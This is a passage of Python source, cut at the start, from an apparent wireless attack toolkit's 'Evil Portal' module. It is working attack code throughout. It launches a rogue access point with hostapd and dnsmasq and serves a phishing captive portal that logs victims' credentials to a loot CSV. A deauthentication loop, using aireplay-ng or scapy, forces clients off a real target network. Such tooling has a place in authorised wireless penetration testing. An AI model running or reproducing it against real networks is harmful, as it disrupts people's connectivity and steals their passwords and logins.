        import scapy.all  # noqa: F401
        return True
    except Exception:
        return False


def deauth_monitor_iface(ap_iface: str) -> str:
    """Pick a monitor-capable adapter on a *different* phy than the AP."""
    if not ap_iface:
        return ""
    ap_phy = radio._phy_for(ap_iface)
    for iface in scalpel.monitor_interfaces():
        if iface == ap_iface:
            continue
        phy = radio._phy_for(iface)
        if ap_phy and phy and phy == ap_phy:
            continue
        return iface
    return ""


class DeauthRunner:
    """Continuously deauth a real BSSID from a second monitor adapter."""

    def __init__(self, target_bssid: str, channel: int, iface: str, job):
        self.target_bssid = target_bssid
        self.channel = str(channel)
        self.iface = iface
        self.job = job
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._proc = None
        self._mon = ""

    def start(self) -> bool:
        if not BSSID_RE.match(self.target_bssid or ""):
            self.job.log(f"!invalid deauth BSSID {self.target_bssid!r}")
            return False
        self._mon = scalpel.start_monitor(self.iface, self.channel, self.job)
        if not self._mon:
            return False
        if tool("aireplay-ng") is not None:
            self._proc = _start_process(
                ["aireplay-ng", "--deauth", "0", "-a", self.target_bssid, self._mon],
                self.job,
            )
            if self._proc is not None:
                time.sleep(0.4)
                if self._proc.poll() is None:
                    self.job.log(f"+ deauth active: {self.target_bssid} from {self._mon}")
                    return True
                self.job.log(f"!aireplay-ng exited {self._proc.returncode}")
                _stop_process(self._proc, "aireplay-ng", self.job)
                self._proc = None
        if _scapy():
            self._thread = threading.Thread(target=self._scapy_loop,
                                            name="cinder-evildeauth", daemon=True)
            self._thread.start()
            self.job.log(f"+ deauth active (scapy): {self.target_bssid} from {self._mon}")
            return True
        self.job.log("!deauth needs aireplay-ng or scapy")
        self._stop_monitor()
        return False

    def _scapy_loop(self) -> None:
        try:
            from scapy.all import Dot11, Dot11Deauth, RadioTap, sendp
            packet = (RadioTap() /
                      Dot11(type=0, subtype=12, addr1="ff:ff:ff:ff:ff:ff",
                            addr2=self.target_bssid, addr3=self.target_bssid) /
                      Dot11Deauth(reason=7))
            while not self._stop.is_set():
                sendp(packet, iface=self._mon, verbose=False)
                self._stop.wait(0.3)
        except Exception as exc:
            self.job.log(f"!deauth: {exc}")

    def stop(self) -> None:
        self._stop.set()
        if self._proc is not None:
            _stop_process(self._proc, "aireplay-ng", self.job)
            self._proc = None
        if self._thread is not None:
            self._thread.join(timeout=5)
            self._thread = None
        self._stop_monitor()

    def _stop_monitor(self) -> None:
        if self._mon:
            scalpel.stop_monitor(self._mon, self.iface, self.job)
            self._mon = ""


# ---------------------------------------------------------------------------
# hostapd / dnsmasq process plumbing
# ---------------------------------------------------------------------------

def _pump(pipe, job) -> None:
    try:
        for line in pipe:
            text = line.rstrip()
            if text:
                job.log(text)
    except (OSError, ValueError):
        pass


def _start_process(argv: list[str], job):
    job.log("$ " + " ".join(argv))
    try:
        proc = subprocess.Popen(
            argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            stdin=subprocess.DEVNULL, text=True, bufsize=1, errors="replace",
            start_new_session=True,
        )
    except OSError as exc:
        job.log(f"!{argv[0]}: {exc}")
        return None
    if proc.stdout is not None:
        threading.Thread(target=_pump, args=(proc.stdout, job), daemon=True).start()
    return proc


def _stop_process(proc, name: str, job) -> None:
    if proc is None:
        return
    if proc.poll() is None:
        try:
            proc.terminate()
            proc.wait(timeout=4)
        except (OSError, subprocess.TimeoutExpired):
            try:
                proc.kill()
                proc.wait(timeout=2)
            except (OSError, subprocess.TimeoutExpired):
                pass
    try:
        if proc.stdout is not None:
            proc.stdout.close()
    except OSError:
        pass
    job.log(f"+ stopped {name}")


def _restore_iface(iface: str, job=None) -> None:
    if not iface:
        return
    run_cmd(["ip", "link", "set", iface, "down"], timeout=6)
    run_cmd(["iw", "dev", iface, "set", "type", "managed"], timeout=8)
    run_cmd(["ip", "link", "set", iface, "up"], timeout=6)
    if tool("nmcli") is not None:
        run_cmd(["nmcli", "device", "set", iface, "managed", "yes"], timeout=8)
    if job is not None:
        job.log(f"+ restored {iface} to managed mode")


def recover(paths, log=None) -> bool:
    """Clean up network state left behind by a crashed portal run."""
    path = _state_path(paths)
    try:
        raw = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        _clear_state(paths)
        return False
    if not isinstance(raw, dict):
        _clear_state(paths)
        return True
    iface = str(raw.get("iface") or "")
    gateway = str(raw.get("gateway") or "")
    if raw.get("redirect") and iface and raw.get("port"):
        try:
            port = int(raw.get("port"))
        except (TypeError, ValueError):
            port = 0
        if port:
            run_cmd(["iptables", "-t", "nat", "-D", "PREROUTING",
                     "-i", iface, "-p", "tcp", "--dport", "80",
                     "-j", "REDIRECT", "--to-ports", str(port)], timeout=8)
            if log is not None:
                log("removed stale portal iptables redirect")
    nat = raw.get("nat")
    if isinstance(nat, dict):
        rules = nat.get("rules")
        state = apnet.NatState(
            enabled=bool(nat.get("enabled", True)),
            upstream=str(nat.get("upstream") or ""),
            ap_iface=str(nat.get("ap_iface") or ""),
            previous_forward=str(nat.get("previous_forward") or ""),
            rules=[list(row) for row in rules] if isinstance(rules, list)
            and all(isinstance(row, list) for row in rules) else [],
        )
        if state.enabled:
            apnet.disable_nat(state, None)
            if log is not None:
                log("removed stale portal NAT rules")
    if iface:
        try:
            ipaddress.IPv4Address(gateway)
            run_cmd(["ip", "addr", "del", f"{gateway}/24", "dev", iface],
                    timeout=6)
        except ValueError:
            pass
        _restore_iface(iface)
        if log is not None:
            log(f"restored {iface}")
    _clear_state(paths)
    return True


def _write_hostapd(path: Path, iface: str, ssid: str, channel: int,
                   options: PortalOptions | None = None,
                   run_dir: Path | None = None) -> None:
    lines = [
        f"interface={iface}",
        "driver=nl80211",
        f"ssid={ssid}",
        "hw_mode=g",
        f"channel={max(1, min(14, int(channel)))}",
        "auth_algs=1",
        "wmm_enabled=1",
        "ignore_broadcast_ssid=0",
    ]
    if options is not None and run_dir is not None:
        apnet.apply_hostapd_filters(
            lines, run_dir, options.allow_macs, options.deny_macs,
            options.max_clients, options.isolate,
        )
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")


def _write_dnsmasq(path: Path, iface: str, gateway: str,
                   nat: bool = False) -> None:
    prefix = ".".join(gateway.split(".")[:3])
    lines = [
        f"interface={iface}",
        "bind-interfaces",
        f"dhcp-range={prefix}.10,{prefix}.100,12h",
        f"dhcp-option=3,{gateway}",
        f"dhcp-option=6,{gateway}",
        "dhcp-authoritative",
        "domain-needed",
        "bogus-priv",
        "log-queries",
        "log-dhcp",
    ]
    lines += apnet.dnsmasq_upstream_conf(nat, gateway)
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")


def ap_interfaces() -> list[dict]:
    """AP-capable interfaces, spare/USB first, default-route last."""
    try:
        rows = [row for row in radio.interface_rows() if row.get("ap")]
    except Exception:
        return []
    rows.sort(key=lambda row: (row.get("default"), not row.get("usb"),
                               row.get("name")))
    return rows


def readiness(sim: bool = False) -> tuple[str, str]:
    """Return ``(status, detail)`` for the Wi-Fi menu and portal screen."""
    if sim:
        return "available", "simulator; hostapd/dnsmasq/AP adapter assumed"
    missing = [name for name in ("hostapd", "dnsmasq") if tool(name) is None]
    if missing:
        return "unavailable", "missing " + ", ".join(missing)
    if radio.ap_iface():
        return "available", "hostapd + dnsmasq + spare AP adapter"
    try:
        rows = [row for row in radio.interface_rows() if row.get("ap")]
    except Exception:
        rows = []
    if rows:
        return "degraded", "only default-route AP adapter; management link may drop"
    return "unavailable", "no AP-capable wireless interface"


# ---------------------------------------------------------------------------
# Runner
# ---------------------------------------------------------------------------

def _pick_iface(options: PortalOptions, job) -> str:
    if options.iface:
        if not radio.ap_capable(options.iface):
            job.log(f"!{options.iface} does not advertise AP mode")
            return ""
        return options.iface
    spare = radio.ap_iface()
    if spare:
        return spare
    rows = ap_interfaces()
    if not rows:
        return ""
    iface = rows[0]["name"]
    job.log(f"!using {iface} even though it carries the default route; "
            "the management link may drop")
    return iface


def _start_portal_server(address, template_text, store, options, token, journal,
                         job, iface):
    """Bind port 80, or 8888 with an iptables redirect as a fallback."""
    host = address[0]
    last_error = ""
    for port in (80, 8888):
        try:
            server = PortalHTTPServer((host, port), template_text, store, options,
                                      token, journal, job=job)
        except OSError as exc:
            last_error = str(exc)
            continue
        redirect = False
        if port != 80:
            if tool("iptables") is None:
                server.server_close()
                last_error = "port 80 busy and iptables unavailable"
                continue
            rc, _, err = run_cmd(["iptables", "-t", "nat", "-A", "PREROUTING", "-i", iface,
                                  "-p", "tcp", "--dport", "80", "-j", "REDIRECT",
                                  "--to-ports", str(port)], timeout=8)
            if rc != 0:
                server.server_close()
                last_error = (err or "iptables redirect failed").strip()
                continue
            redirect = True
        thread = threading.Thread(target=server.serve_forever,
                                  name="cinder-evilportal-http", daemon=True)
        try:
            thread.start()
        except Exception as exc:
            try:
                server.server_close()
            except Exception:
                pass
            if redirect:
                run_cmd(["iptables", "-t", "nat", "-D", "PREROUTING",
                         "-i", iface, "-p", "tcp", "--dport", "80",
                         "-j", "REDIRECT", "--to-ports", str(port)], timeout=8)
            return None, 0, False, str(exc)
        return server, port, redirect, ""
    return None, 0, False, last_error


def _stop_portal_server(server, redirect: bool, port: int, iface: str, job) -> None:
    if server is not None:
        try:
            server.shutdown()
            server.server_close()
        except Exception:
            pass
    if redirect:
        run_cmd(["iptables", "-t", "nat", "-D", "PREROUTING", "-i", iface,
                 "-p", "tcp", "--dport", "80", "-j", "REDIRECT",
                 "--to-ports", str(port)], timeout=8)


def run(paths, options: PortalOptions, job) -> bool:
    """Start the portal until its duration expires or the operator stops it."""
    options = normalise_options(paths, dataclasses.replace(options), save=False)
    errors = validate_options(paths, options)
    if errors:
        for error in errors:
            job.log("!" + error)
        return False
    template = template_from_path(paths, options.template)
    if template is None:
        job.log("!portal template is not readable")
        return False
    text, tag, error = read_template(template.path)
    if error:
        job.log("!" + error)
        return False
    ap_name = clean_ssid(options.ap_name or tag or DEFAULT_AP_NAME)
    options.ap_name = ap_name

    held = radio.acquire("evilportal")
    if not held.ok:
        job.log(f"!radio busy with {held.holder}")
        return False
    try:
        recover(paths, job.log)
        return _run_locked(paths, options, template, text, job)
    finally:
        radio.release("evilportal")


def _run_locked(paths, options: PortalOptions, template: PortalTemplate,
                template_text: str, job) -> bool:
    if tool("hostapd") is None or tool("dnsmasq") is None:
        job.log("!hostapd and dnsmasq are required")
        return False
    iface = _pick_iface(options, job)
    if not iface:
        job.log("!no AP-capable wireless interface")
        return False
    gateway = str(ipaddress.IPv4Address(options.gateway))
    duration = max(MIN_DURATION, min(MAX_DURATION, _as_int(options.duration, DEFAULT_DURATION)))
    extended_duration = max(MIN_DURATION, min(MAX_DURATION,
                                              _as_int(options.extended_duration, 300)))
    ap_name = clean_ssid(options.ap_name)
    options.ap_name = ap_name

    loot_root(paths)
    root = runs_root(paths) / (
        dt.datetime.now().strftime("%Y%m%d-%H%M%S-") + secrets.token_hex(3))
    root.mkdir(parents=True, exist_ok=True, mode=0o700)
    try:
        os.chmod(root, 0o700)
    except OSError:
        pass
    hostapd_conf = root / "cinder-evilportal-hostapd.conf"
    dnsmasq_conf = root / "cinder-evilportal-dnsmasq.conf"
    journal_path = root / "portal.log"
    creds_path = loot_root(paths) / f"{template.csv_stem}_creds.csv"
    token = secrets.token_urlsafe(9)
    store = CredentialStore(creds_path, ap_name, options.password_mode)
    journal = lambda line: _journal(journal_path, line)

    verify_iface = options.verify_iface
    verify_enabled = options.verify
    if verify_iface:
        try:
            rows = {row.get("name"): row for row in radio.interface_rows()}
        except Exception:
            rows = {}
        row = rows.get(verify_iface)
        if (verify_iface == iface or not row or row.get("default")
                or row.get("type") != "managed"):
            job.log(f"!verify interface {verify_iface} is not a spare managed interface")
            verify_iface = ""
    if verify_enabled and not verify_iface:
        verify_iface = spare_sta_iface(iface)
    if verify_enabled and not verify_iface:
        job.log("!verify disabled: no spare managed interface")
        verify_enabled = False
    options.verify = verify_enabled
    options.verify_iface = verify_iface

    job.log("# Evil Portal")
    job.log(f"template  {template.path.name}  ssid {ap_name!r}  ch{options.channel}  "
            f"gateway {gateway}")
    job.log(f"interface {iface}  duration {duration}s  deauth "
            f"{'on' if options.deauth else 'off'}  verify "
            f"{'on' if verify_enabled else 'off'}")
    job.log(f"creds     {creds_path}")
    job.log("Authorized testing only. Stop with esc.")
    job.log(f"# admin token {token}  /creds?token=...  /ssid?token=...")

    _write_hostapd(hostapd_conf, iface, ap_name, options.channel, options, root)
    _write_dnsmasq(dnsmasq_conf, iface, gateway, options.nat)

    hostapd_proc = None
    dnsmasq_proc = None
    server = None
    redirect = False
    port = 0
    deauth = None
    nat_state = apnet.NatState()

    def persist_state() -> None:
        nat_data = None
        if nat_state.enabled:
            nat_data = {
                "enabled": True,
                "upstream": nat_state.upstream,
                "ap_iface": nat_state.ap_iface,
                "previous_forward": nat_state.previous_forward,
                "rules": nat_state.rules,
            }
        _save_state(paths, {
            "iface": iface, "gateway": gateway,
            "redirect": bool(redirect), "port": int(port or 0),
            "nat": nat_data, "started": time.time(),
        })

    persist_state()
    try:
        if tool("nmcli") is not None:
            run_cmd(["nmcli", "device", "set", iface, "managed", "no"], timeout=8)
        run_cmd(["ip", "link", "set", iface, "down"], timeout=6)
        run_cmd(["iw", "dev", iface, "set", "type", "managed"], timeout=8)
        run_cmd(["ip", "link", "set", iface, "up"], timeout=6)
        run_cmd(["ip", "addr", "replace", f"{gateway}/24", "dev", iface], timeout=8)

        hostapd_proc = _start_process(["hostapd", str(hostapd_conf)], job)
        dnsmasq_proc = _start_process(
            ["dnsmasq", "--conf-file=" + str(dnsmasq_conf), "--no-daemon"], job)
        if hostapd_proc is None or dnsmasq_proc is None:
            job.log("!could not start the AP services")
            return False
        time.sleep(1.2)
        for name, proc in (("hostapd", hostapd_proc), ("dnsmasq", dnsmasq_proc)):
            if proc.poll() is not None:
                job.log(f"!{name} exited with status {proc.returncode}")
                return False
        if options.nat:
            upstream = options.upstream or radio.default_iface()
            if upstream and upstream != iface:
                nat_state = apnet.enable_nat(upstream, iface, job)
                persist_state()
            else:
                job.log("!NAT skipped: no separate upstream interface")

        server, port, redirect, error = _start_portal_server(
            (gateway, 0), template_text, store, options, token, journal, job, iface)
        if server is None:
            job.log("!portal HTTP server failed: " + (error or "unknown error"))
            return False
        persist_state()
        job.log(f"+ portal http://{gateway}/  (ssid {ap_name!r}, port {port})")

        if options.deauth:
            mon = deauth_monitor_iface(iface)
            if mon:
                deauth = DeauthRunner(options.target_bssid, options.channel, mon, job)
                if not deauth.start():
                    deauth = None
            else:
                job.log("!deauth needs a second monitor-capable adapter; "
                        "continuing without it")

        started = time.monotonic()
        deadline = started + duration
        extended = False
        seen_total = 0
        while not job.cancel_event.is_set() and not server.stop_event.is_set():
            now = time.monotonic()
            if now >= deadline:
                job.log("!duration reached")
                break
            if server.pending_ssid:
                new_ssid = clean_ssid(server.pending_ssid, ap_name)
                server.pending_ssid = ""
                if new_ssid != ap_name:
                    _stop_process(hostapd_proc, "hostapd", job)
                    hostapd_proc = None
                    ap_name = new_ssid
                    store.ap_name = ap_name
                    _write_hostapd(hostapd_conf, iface, ap_name, options.channel, options, root)
                    hostapd_proc = _start_process(["hostapd", str(hostapd_conf)], job)
                    if hostapd_proc is None:
                        job.log("!could not restart hostapd")
                        break
                    time.sleep(0.6)
                    if hostapd_proc.poll() is not None:
                        job.log(f"!hostapd exited {hostapd_proc.returncode} "
                                "after the SSID change")
                        break
                    job.log(f"+ portal SSID changed to {ap_name!r}")
            total = store.total()
            if total != seen_total:
                seen_total = total
                job.log(f"+ {total} credential(s) captured")
            if (options.extend_on_activity and not extended and total > 0
                    and extended_duration > 0):
                deadline += extended_duration
                extended = True
                job.log(f"+ activity detected; extended by {extended_duration}s")
            remaining = max(0.0, deadline - now)
            job.progress(min(1.0, (now - started) / max(1.0, deadline - started)),
                         f"{int(remaining)}s left · {total} captured")
            time.sleep(0.2)

        if job.cancel_event.is_set():
            job.log("!cancelled by operator")
        elif server.stop_event.is_set():
            job.log("+ password verified; stopping the portal")
        return True
    finally:
        if deauth is not None:
            deauth.stop()
        apnet.disable_nat(nat_state, job)
        _stop_portal_server(server, redirect, port, iface, job)
        _stop_process(dnsmasq_proc, "dnsmasq", job)
        _stop_process(hostapd_proc, "hostapd", job)
        run_cmd(["ip", "addr", "del", f"{gateway}/24", "dev", iface], timeout=6)
        _restore_iface(iface, job)
        _clear_state(paths)
        job.log(f"+ creds {creds_path}")
        job.log(f"+ {store.total()} credential(s) captured; log {journal_path}")
